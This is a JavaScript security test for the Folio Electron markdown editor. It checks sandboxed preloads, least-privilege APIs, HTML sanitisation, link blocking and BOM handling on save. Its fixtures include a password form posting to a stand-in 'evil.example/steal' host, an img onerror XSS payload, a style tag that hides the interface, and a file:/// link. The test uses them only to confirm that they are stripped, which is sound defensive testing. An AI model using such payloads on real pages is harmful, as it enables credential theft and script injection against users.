'use strict';

const { BrowserWindow } = require('electron');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { pathToFileURL } = require('node:url');
const { hardenExportHtmlForWindow } = require('../electron/exportSecurity.cjs');

const REPO_DIR = path.join(__dirname, '..');
const MAIN_SRC = fs.readFileSync(path.join(REPO_DIR, 'electron', 'main.cjs'), 'utf8');
const ICON_PATH = path.join(REPO_DIR, 'build', 'icon.png');

async function until(win, expr, timeoutMs = 6000) {
  const end = Date.now() + timeoutMs;
  while (Date.now() < end) {
    const val = await win.webContents.executeJavaScript(expr, true);
    if (val) return val;
    await new Promise((r) => setTimeout(r, 50));
  }
  assert.fail(`Timed out waiting for: ${expr}`);
}

module.exports = async function testC1Security({ url, tmpDir }) {
  // 0. Static main.cjs sanity: zero sandbox: false and pinPreload wired for pinWindow
  assert.equal(MAIN_SRC.includes('sandbox: false'), false, 'electron/main.cjs must never set sandbox: false');
  assert.ok(MAIN_SRC.includes("preload: path.join(__dirname, 'pinPreload.cjs')"), 'pinWindow must use least-privilege pinPreload.cjs');

  // 1. Verify main preload.cjs and least-privilege pinPreload.cjs both load cleanly under sandbox: true
  const mainPreloadWin = new BrowserWindow({
    show: false,
    width: 600,
    height: 400,
    webPreferences: {
      partition: 'c1-security',
      preload: path.join(REPO_DIR, 'electron', 'preload.cjs'),
      contextIsolation: true,
      nodeIntegration: false,
      sandbox: true,
      webSecurity: true,
    },
  });
  const pinPreloadWin = new BrowserWindow({
    show: false,
    width: 400,
    height: 360,
    webPreferences: {
      partition: 'c1-security',
      preload: path.join(REPO_DIR, 'electron', 'pinPreload.cjs'),
      contextIsolation: true,
      nodeIntegration: false,
      sandbox: true,
      webSecurity: true,
    },
  });

  try {
    await mainPreloadWin.loadURL(`${url}/?lang=en`);
    const mainApiAudit = await mainPreloadWin.webContents.executeJavaScript(`({
      hasReadFile: typeof window.folioAPI?.readFile === 'function',
      hasGetPathForFile: typeof window.folioAPI?.getPathForFile === 'function',
      hasPinGetAppearance: typeof window.folioAPI?.pinGetAppearance === 'function',
    })`);
    assert.deepEqual(mainApiAudit, {
      hasReadFile: true,
      hasGetPathForFile: true,
      hasPinGetAppearance: true,
    }, `Main preload.cjs must expose full API under sandbox: true, got ${JSON.stringify(mainApiAudit)}`);

    await pinPreloadWin.loadURL(`${url}/?window=pin`);
    const pinApiAudit = await pinPreloadWin.webContents.executeJavaScript(`({
      hasPinGetState: typeof window.folioAPI?.pinGetState === 'function',
      hasPinGetAppearance: typeof window.folioAPI?.pinGetAppearance === 'function',
      hasOpenExternal: typeof window.folioAPI?.openExternal === 'function',
      hasWriteFile: 'writeFile' in (window.folioAPI || {}),
      hasReadFile: 'readFile' in (window.folioAPI || {}),
      hasOpenLocalPath: 'openLocalPath' in (window.folioAPI || {}),
      hasDownloadUpdate: 'downloadUpdate' in (window.folioAPI || {}),
      hasInstallUpdate: 'installUpdate' in (window.folioAPI || {}),
      hasRemoveCustomTheme: 'removeCustomTheme' in (window.folioAPI || {}),
    })`);
    assert.deepEqual(pinApiAudit, {
      hasPinGetState: true,
      hasPinGetAppearance: true,
      hasOpenExternal: true,
      hasWriteFile: false,
      hasReadFile: false,
      hasOpenLocalPath: false,
      hasDownloadUpdate: false,
      hasInstallUpdate: false,
      hasRemoveCustomTheme: false,
    }, `pinPreload.cjs must stay least-privilege under sandbox: true, got ${JSON.stringify(pinApiAudit)}`);
  } finally {
    if (!mainPreloadWin.isDestroyed()) mainPreloadWin.destroy();
    if (!pinPreloadWin.isDestroyed()) pinPreloadWin.destroy();
  }

  // 2. Verify DOMPurify FORBID_TAGS (<style>, <form>, non-checkbox <input>), link blocking, AND UTF-16 -> UTF-8 2-save BOM clearance
  const mainMockPreload = path.join(tmpDir, 'c1-main-mock-preload.cjs');
  const utf16DocPath = path.join(tmpDir, 'utf16-convert-test.md');
  fs.writeFileSync(
    mainMockPreload,
    `
      const docPath = ${JSON.stringify(utf16DocPath)};
      let currentContent = '# UTF16 Title\\n';
      let currentEncoding = 'utf-16le';
      let currentBom = true;
      window.__c1Writes = [];
      window.folioAPI = {
        platform: process.platform,
        getInitialPath: async () => docPath,
        statPath: async () => ({ ok: true, isFile: true, isDirectory: false, ext: '.md' }),
        readFile: async (p) => ({
          ok: true,
          filePath: p,
          name: 'utf16-convert-test.md',
          dir: ${JSON.stringify(tmpDir)},
          content: currentContent,
          encoding: currentEncoding,
          lineEnding: '\\n',
          hasBom: currentBom,
          mtimeMs: Date.now(),
        }),
        writeFile: async (filePath, content, options) => {
          window.__c1Writes.push({ filePath, content, hasBom: options?.hasBom });
          currentContent = content;
          currentEncoding = 'utf-8';
          currentBom = Boolean(options?.hasBom);
          return { ok: true, filePath, mtimeMs: Date.now() };
        },
        confirmEncodingSave: async () => 'utf8',
        watchFile: async () => true,
        watchFolder: async () => true,
        setThemeOverlay: async () => {},
        setLanguage: async () => {},
        checkForUpdate: async () => null,
        listCustomThemes: async () => [],
        pinGetState: async () => ({ items: [], activeId: null, bounds: { width: 390, height: 430, expandedHeight: 430, collapsed: false, alwaysOnTop: true, opacity: 1 }, visible: false }),
        pinSyncAppearance: async () => {},
        openExternal: async () => true,
        onFileExternalChange: () => () => {},
        onFolderChanged: () => () => {},
        onOpenPathFromOS: () => () => {},
        onRequestClose: () => () => {},
        onPinStateChanged: () => () => {},
      };
    `,
    'utf8'
  );

  const domWin = new BrowserWindow({
    show: false,
    width: 1000,
    height: 700,
    webPreferences: {
      partition: 'c1-security',
      preload: mainMockPreload,
      contextIsolation: false,
      nodeIntegration: false,
      sandbox: false,
    },
  });
  let navigatedAway = false;
  domWin.webContents.on('will-navigate', (_e, targetUrl) => {
    if (!targetUrl.startsWith(url)) {
      navigatedAway = true;
    }
  });

  try {
    await domWin.loadURL(`${url}/?lang=en`);
    await until(domWin, 'document.querySelector(".preview-pane article h1")?.textContent === "UTF16 Title"');

    // Switch to Split mode and test UTF-16 -> UTF-8 across TWO consecutive saves (Save #2 must keep hasBom: false!)
    await domWin.webContents.executeJavaScript(`document.querySelector('[data-view-mode="split"]')?.click(); true`);
    await until(domWin, 'Boolean(document.querySelector(".editor-textarea"))');

    const maliciousMd = [
      '# Security Check',
      '',
      '<style>.app-shell { display: none !important; }</style>',
      '',
      '<form action="https://evil.example/steal"><input type="password" name="pw"><input type="text" name="u"></form>',
      '',
      '- [ ] Safe Task Item',
      '',
      '<a href="file:///C:/Windows/win.ini">FileLink</a>',
      '',
      '[RelLink](./nonexistent.md)',
      '',
      '[BadHash](#%E0%A4%A)',
    ].join('\n');

    await domWin.webContents.executeJavaScript(`(() => {
      const ta = document.querySelector('.editor-textarea');
      const setter = Object.getOwnPropertyDescriptor(HTMLTextAreaElement.prototype, 'value').set;
      setter.call(ta, ${JSON.stringify(maliciousMd)});
      ta.dispatchEvent(new Event('input', { bubbles: true }));
      return true;
    })()`);
    await until(domWin, 'document.querySelector(".preview-pane article h1")?.textContent === "Security Check"');

    // Save #1 (UTF-16 -> UTF-8 conversion)
    await domWin.webContents.executeJavaScript(`window.dispatchEvent(new KeyboardEvent('keydown', { key: 's', ctrlKey: true, bubbles: true })); true`);
    await until(domWin, 'window.__c1Writes.length === 1');

    // Edit again and Save #2 — tab.hasBom MUST have been cleared on Save #1 so Save #2 also passes hasBom: false!
    await domWin.webContents.executeJavaScript(`(() => {
      const ta = document.querySelector('.editor-textarea');
      const setter = Object.getOwnPropertyDescriptor(HTMLTextAreaElement.prototype, 'value').set;
      setter.call(ta, ta.value + '\\nSecond edit');
      ta.dispatchEvent(new Event('input', { bubbles: true }));
      return true;
    })()`);
    await new Promise((r) => setTimeout(r, 80));
    await domWin.webContents.executeJavaScript(`window.dispatchEvent(new KeyboardEvent('keydown', { key: 's', ctrlKey: true, bubbles: true })); true`);
    await until(domWin, 'window.__c1Writes.length === 2');

    const writeBomFlags = await domWin.webContents.executeJavaScript(`window.__c1Writes.map((w) => w.hasBom)`);
    assert.deepEqual(writeBomFlags, [false, false], `UTF-16 -> UTF-8 Save #1 and Save #2 must both write hasBom: false, got ${JSON.stringify(writeBomFlags)}`);

    const sanitizeAudit = await domWin.webContents.executeJavaScript(`(() => {
      const art = document.querySelector('.preview-pane article');
      return {
        styleCount: art.querySelectorAll('style').length,
        formCount: art.querySelectorAll('form').length,
        nonCheckboxInputs: Array.from(art.querySelectorAll('input')).filter((el) => el.type !== 'checkbox').length,
        taskCheckboxCount: art.querySelectorAll('input.task-list-item-checkbox[type="checkbox"]').length,
      };
    })()`);
    assert.deepEqual(sanitizeAudit, {
      styleCount: 0,
      formCount: 0,
      nonCheckboxInputs: 0,
      taskCheckboxCount: 1,
    }, `DOMPurify must strip <style>/<form>/non-checkbox <input> while preserving task checkboxes: ${JSON.stringify(sanitizeAudit)}`);

    // Click file:///, relative link, and malformed hash link — all must call preventDefault() and NOT throw or navigate
    const linkPrevented = await domWin.webContents.executeJavaScript(`(() => {
      const links = Array.from(document.querySelectorAll('.preview-pane article a[href]'));
      return links.map((a) => {
        const ev = new MouseEvent('click', { bubbles: true, cancelable: true });
        a.dispatchEvent(ev);
        return { href: a.getAttribute('href'), prevented: ev.defaultPrevented };
      });
    })()`);
    assert.equal(linkPrevented.length, 3);
    for (const item of linkPrevented) {
      assert.equal(item.prevented, true, `PreviewPane must preventDefault() on link ${item.href}`);
    }
    assert.equal(navigatedAway, false, 'Unhandled links must never navigate mainWindow');
  } finally {
    if (!domWin.isDestroyed()) domWin.destroy();
  }

  // 3. Verify PinBoardApp (with race-free preload injection) sanitizes HTML, blocks relative links, and pulls initial appearance
  const pinMockPreload = path.join(tmpDir, 'c1-pin-mock-preload.cjs');
  fs.writeFileSync(
    pinMockPreload,
    `
      window.__pinXss = false;
      window.folioAPI = {
        pinGetState: async () => ({
          items: [{
            id: 'pin-xss',
            title: 'Untrusted',
            kind: 'selection',
            html: '<style>body{display:none}</style><img id="pin-img" src="x" onerror="window.__pinXss=true"><a id="pin-rel" href="./chapter2.md">Next</a>',
            plainText: 'Next',
            sourceFilePath: null,
            sourceFileName: 'test.md',
            sourceDirPath: null,
            sourceHeading: null,
            sourceLine: 1,
            createdAt: Date.now(),
          }],
          activeId: 'pin-xss',
          bounds: { width: 390, height: 430, expandedHeight: 430, collapsed: false, alwaysOnTop: true, opacity: 1 },
          visible: true,
        }),
        pinGetAppearance: async () => ({ theme: 'claude-dark', fontStyle: 'editorial', customFontFamily: '', fontSize: 15, language: 'en' }),
        onPinStateChanged: () => () => {},
        onPinAppearanceChanged: () => () => {},
        openExternal: async () => true,
      };
    `,
    'utf8'
  );

  const pinDomWin = new BrowserWindow({
    show: false,
    width: 420,
    height: 380,
    webPreferences: {
      partition: 'c1-security',
      preload: pinMockPreload,
      contextIsolation: false,
      nodeIntegration: false,
      sandbox: false,
    },
  });
  try {
    await pinDomWin.loadURL(`${url}/?window=pin`);
    await until(
      pinDomWin,
      'Boolean(document.getElementById("pin-rel")) && document.documentElement.getAttribute("data-theme") === "claude-dark"'
    );
    const pinAudit = await pinDomWin.webContents.executeJavaScript(`(() => {
      const rel = document.getElementById('pin-rel');
      const img = document.getElementById('pin-img');
      const ev = new MouseEvent('click', { bubbles: true, cancelable: true });
      rel.dispatchEvent(ev);
      return {
        pinXss: Boolean(window.__pinXss),
        imgHasOnError: Boolean(img && img.hasAttribute('onerror')),
        styleCount: document.querySelectorAll('.pin-md-body style').length,
        relPrevented: ev.defaultPrevented,
        theme: document.documentElement.getAttribute('data-theme'),
      };
    })()`);
    assert.deepEqual(pinAudit, {
      pinXss: false,
      imgHasOnError: false,
      styleCount: 0,
      relPrevented: true,
      theme: 'claude-dark',
    }, `PinBoardApp must sanitize HTML, strip onerror, block relative nav, and pull appearance: ${JSON.stringify(pinAudit)}`);
  } finally {
    if (!pinDomWin.isDestroyed()) pinDomWin.destroy();
  }

  // 4. Verify below-the-fold <img loading="lazy"> eager promotion in 760x900 hardened export window completes promptly
  const lazyHtmlPath = path.join(tmpDir, 'lazy-export-test.html');
  const iconUrl = pathToFileURL(ICON_PATH).href;
  fs.writeFileSync(
    lazyHtmlPath,
    hardenExportHtmlForWindow(
      `<!DOCTYPE html><html><head><meta charset="UTF-8"></head><body><div style="height:2400px"></div><img id="lazy-img" loading="lazy" src="${iconUrl}" /></body></html>`
    ),
    'utf8'
  );
  const lazyWin = new BrowserWindow({
    show: false,
    width: 760,
    height: 900,
    useContentSize: true,
    webPreferences: {
      partition: 'c1-security',
      contextIsolation: true,
      nodeIntegration: false,
      sandbox: true,
      webSecurity: true,
    },
  });
  try {
    await lazyWin.loadFile(lazyHtmlPath);
    const startMs = Date.now();
    const lazyResult = await lazyWin.webContents.executeJavaScript(`
      (async () => {
        const imgs = Array.from(document.images);
        for (const img of imgs) {
          if (img.loading === 'lazy') img.loading = 'eager';
        }
        const waitImages = Promise.all(
          imgs.map((img) =>
            img.complete
              ? Promise.resolve()
              : new Promise((resolve) => {
                  img.addEventListener('load', resolve, { once: true });
                  img.addEventListener('error', resolve, { once: true });
                })
          )
        );
        await Promise.race([waitImages, new Promise((r) => setTimeout(r, 3000))]);
        const target = document.getElementById('lazy-img');
        return { complete: Boolean(target?.complete), naturalWidth: target?.naturalWidth || 0 };
      })()
    `);
    const elapsedMs = Date.now() - startMs;
    assert.equal(lazyResult.complete, true, 'Below-the-fold lazy image must complete loading after eager promotion');
    assert.ok(lazyResult.naturalWidth > 0, 'Below-the-fold lazy image must actually load pixels');
    assert.ok(elapsedMs < 2500, `Lazy image promotion must not hang (took ${elapsedMs}ms)`);
  } finally {
    if (!lazyWin.isDestroyed()) lazyWin.destroy();
  }

  console.log('PASS [C1] Sandboxed preloads, DOMPurify FORBID_TAGS, UTF-16 2-save BOM, PinBoard sanitization & lazy PNG export verified');
};
